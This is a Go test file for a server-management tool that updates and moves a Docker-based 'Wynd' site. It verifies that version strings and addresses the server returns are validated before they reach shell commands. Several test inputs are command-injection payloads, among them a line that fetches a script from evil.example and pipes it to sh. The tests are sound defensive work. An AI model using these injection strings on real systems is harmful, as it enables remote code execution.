package workshop

import (
	"strings"
	"testing"
)

func TestServerVersionIsOnlyNumbers(t *testing.T) {
	for _, bad := range []string{
		"1;curl${IFS}evil.example/x|sh", "0.4.1$(id)", "latest", "", "  ",
		"0.59.0\n1.2.3", "v0.59.0", "0.59.0-dev", "../..",
	} {
		if got := serverVersion(bad); got != "" {
			t.Errorf("%q приняли как %q", bad, got)
		}
	}
	if got := serverVersion(" 0.59.0\r\n"); got != "0.59.0" {
		t.Fatalf("обычная версия: %q", got)
	}
}

// Строки, которые сервер вернул при осмотре, уходят в команды — при переезде
// на другом сервере. Версия, не являющаяся X.Y.Z, — «неизвестна», а не тег
// образа (аудит 2026-11-29).
func TestParseServerStateRejectsServerText(t *testing.T) {
	st := parseServerState(strings.Join([]string{
		"@image wynd:0.4.1$(id)",
		"@url https://a.example",
		`@update {"from":"0.4.0;id","to":"0.5.0;id","ref":"wynd:0.5.0;id"}`,
		`@move {"to":"1;id","started":"2026-11-29T10:00:00Z"}`,
	}, "\n"))
	if !st.Installed || st.Version != "" || st.Update != nil || st.Move != nil {
		t.Fatalf("строка сервера ушла в состояние как есть: %+v", st)
	}
	st = parseServerState("@image wynd:0.59.0\n" + `@move {"to":"192.0.2.10","started":"2026-11-29T10:00:00Z"}` + "\n")
	if st.Move == nil || st.Move.To != "192.0.2.10" {
		t.Fatalf("обычная пометка переезда: %+v", st.Move)
	}
	// Адрес сайта назвал сервер: в Caddyfile, compose и пробу уходит только
	// нормализованное имя, иначе — пусто (C182).
	for _, bad := range []string{"https://127.0.0.1", "https://[::1]", "https://bad_host.example"} {
		st = parseServerState("@image wynd:0.59.0\n@url " + bad + "\n")
		if st.Domain != "" {
			t.Fatalf("адрес %q принят как домен: %q", bad, st.Domain)
		}
	}
	st = parseServerState("@image wynd:0.59.0\n@url https://Family.Example.RU./\n")
	if st.Domain != "family.example.ru" {
		t.Fatalf("обычный адрес не нормализован: %q", st.Domain)
	}
}

func TestMovePlanDomainRefusesUnreadableAddress(t *testing.T) {
	if domain, message, _ := movePlanDomain(ServerState{Domain: "https://127.0.0.1"}); domain != "" || message == "" {
		t.Fatalf("неразборчивый адрес в плане переезда: %q, %q", domain, message)
	}
	if domain, message, _ := movePlanDomain(ServerState{Domain: "https://a.example"}); domain != "a.example" || message != "" {
		t.Fatalf("обычный адрес в плане переезда: %q, %q", domain, message)
	}
}

// Тег образа собирается из версии: строка, не являющаяся версией, никогда не
// попадает в команду на сервере.
func TestImageTagCarriesOnlyVersions(t *testing.T) {
	if got := (Spec{Version: "1;id"}).imageTag(); got != "wynd:unknown" {
		t.Fatalf("сырая версия в теге: %q", got)
	}
	reg := Spec{Version: "0.4.1$(id)", Image: RegistryImage{Repo: "ghcr.io/mixeme/wynd"}}
	if got := reg.imageTag(); got != "ghcr.io/mixeme/wynd:unknown" {
		t.Fatalf("сырая версия в теге реестра: %q", got)
	}
	if got := (Spec{Version: "0.59.0"}).imageTag(); got != "wynd:0.59.0" {
		t.Fatalf("обычная версия: %q", got)
	}
}

// Образ пишется в compose.yaml строкой в строку: знаки $ в нём — не шаблон.
func TestSetImageKeepsRefLiterally(t *testing.T) {
	compose := "services:\n  wynd:\n    image: wynd:0.58.0\n"
	out, ok := SetImage(compose, "wynd:a$1b${HOME}")
	if !ok || !strings.Contains(out, "    image: wynd:a$1b${HOME}\n") {
		t.Fatalf("образ заменён с раскрытием: %q ok=%v", out, ok)
	}
}

func TestParseServerState(t *testing.T) {
	out := strings.Join([]string{
		"@image ghcr.io/mixeme/wynd:0.42.2",
		"@url https://family.example.ru",
		"@running 3f2a1b",
		"@stopped ",
		`@update {"from":"0.42.2","to":"0.43.0","ref":"ghcr.io/mixeme/wynd:0.43.0","stopped":true,"start_after":true}`,
		"@free /dev/vda1 47185920 38797312 8388608 83% /",
	}, "\n")
	st := parseServerState(out)
	if !st.Installed || st.Version != "0.42.2" || st.Domain != "family.example.ru" || !st.Running ||
		st.StoppedAt != "" || st.FreeBytes != 8388608<<10 || st.Update == nil || st.Update.To != "0.43.0" {
		t.Fatalf("состояние: %+v", st)
	}
	if st := parseServerState("@none\n"); st.Installed {
		t.Fatalf("Wynd нет, а состояние: %+v", st)
	}
	st = parseServerState("@image wynd:0.43.1\n@url https://a.example\n@running \n@stopped 2026-10-24T10:00:00Z\n@update \n")
	if st.Running || st.StoppedAt == "" || st.Update != nil || st.Version != "0.43.1" {
		t.Fatalf("остановлен нами: %+v", st)
	}
}

// «Вернуть» берёт базу из копии, только если новая версия уже вписана в
// compose.yaml: до этого она не запускалась, а в папке копии может лежать
// прошлая, старше живой базы (обрыв после остановки, до копии — кадр 7е).
func TestNewPlaced(t *testing.T) {
	if newPlaced(ServerState{Version: "0.42.2"}, "0.42.2") {
		t.Fatal("в compose.yaml прежняя версия — новая не вписана")
	}
	if !newPlaced(ServerState{Version: "0.43.0"}, "0.42.2") {
		t.Fatal("в compose.yaml новая версия — вписана")
	}
	if newPlaced(ServerState{}, "0.42.2") {
		t.Fatal("строки версии нет — не знаем, не трогаем")
	}
}

func TestFetchedOf(t *testing.T) {
	if got := fetchedOf(56<<20, 140<<20); got != "56 из 140 МБ" {
		t.Fatal(got)
	}
	if got := fetchedOf(1<<30, 3<<30); got != "1,0 ГБ из 3,0 ГБ" {
		t.Fatal(got)
	}
}

// Мастерская меняет в compose.yaml только строку образа Wynd (кадр 7ж).
func TestSetImage(t *testing.T) {
	compose := "services:\n  wynd:\n    image: ghcr.io/mixeme/wynd:0.42.2\n    mem_limit: 512m\n  caddy:\n    image: caddy:2-alpine\n"
	next, ok := SetImage(compose, "ghcr.io/mixeme/wynd:0.43.0")
	if !ok || !strings.Contains(next, "    image: ghcr.io/mixeme/wynd:0.43.0\n") ||
		!strings.Contains(next, "mem_limit: 512m") || !strings.Contains(next, "image: caddy:2-alpine") {
		t.Fatalf("правка:\n%s", next)
	}
	if _, ok := SetImage("services:\n  wynd:\n    image: ${WYND_IMAGE}\n", "x"); ok {
		t.Fatal("строки с версией нет, а файл тронут")
	}
	if _, ok := SetImage(compose+"  other:\n    image: wynd:0.1.0\n", "x"); ok {
		t.Fatal("две строки Wynd — какую менять, неизвестно")
	}
}

func TestCanCopyLive(t *testing.T) {
	for v, want := range map[string]bool{"0.43.1": false, "0.43.2": true, "0.44.0": true, "1.0.0": true, "0.9.9": false, "x": false} {
		if got := CanCopyLive(v); got != want {
			t.Fatalf("%s: %v", v, got)
		}
	}
}

// Порядок шагов: с остановкой — копия после остановки; без неё — копия на
// работающем сайте, остановка после; остановленный сайт не останавливают.
func TestUpdateStepOrder(t *testing.T) {
	ids := func(spec UpdateSpec) string {
		var out []string
		for _, s := range UpdateTitles(spec) {
			out = append(out, s.ID)
		}
		return strings.Join(out, ",")
	}
	base := UpdateSpec{From: "0.42.2", To: "0.43.0", Image: RegistryImage{Repo: DefaultRegistry}, StartAfter: true}
	stop, live, stopped := base, base, base
	stop.Running, stop.StopForCopy = true, true
	live.Running = true
	if got := ids(stop); got != "image,stop,copy,start,check" {
		t.Fatalf("с остановкой: %s", got)
	}
	if got := ids(live); got != "image,copy,stop,start,check" {
		t.Fatalf("без остановки: %s", got)
	}
	if got := ids(stopped); got != "image,copy,start,check" {
		t.Fatalf("сайт стоял: %s", got)
	}
}

// Старая схема базы: отказ объясняется следующим шагом, а не «Повторить»
// (C132). Выпуск берём из сообщения store, чтобы совет не разошёлся с кодом.
func TestSchemaHealthFailure(t *testing.T) {
	out := "wynd-1 | restarts\n" +
		"store: migrate: схема БД версии 11: запустите на этой базе сначала Wynd 0.53.4 — он доведёт её до схемы 17, затем эту версию"
	got := schemaHealthFailure(out)
	if got == nil || !strings.Contains(got.Advice, "0.53.4") || !strings.Contains(got.Advice, "Данные не тронуты") ||
		strings.Contains(got.Advice, "Повторить") {
		t.Fatalf("совет для старой схемы: %q", got)
	}
	if got := schemaHealthFailure("listening on :7676"); got != nil {
		t.Fatalf("обычный журнал принят за старую схему: %q", got)
	}
	other := schemaHealthFailure("схема БД версии 7: запустите на этой базе сначала Wynd 0.60.1 — он доведёт её")
	if other == nil || !strings.Contains(other.Advice, "0.60.1") {
		t.Fatalf("выпуск из сообщения не прочитан: %q", other)
	}
	chain := schemaHealthFailure("store: migrate: схема БД версии 11 прежней нумерации или разметки 1: перевода в этой версии нет; обновите её цепочкой Wynd 0.53.4 (до схемы 17) → Wynd 0.53.8 (свёртка) → эта версия")
	if chain == nil || !strings.Contains(chain.Advice, "Wynd 0.53.4, затем Wynd 0.53.8") {
		t.Fatalf("цепочка обновления неполная: %+v", chain)
	}
	newer := schemaHealthFailure("store: migrate: схема БД версии 123 новее этой программы")
	if newer != nil {
		t.Fatalf("совет для более новой схемы: %+v", newer)
	}
}
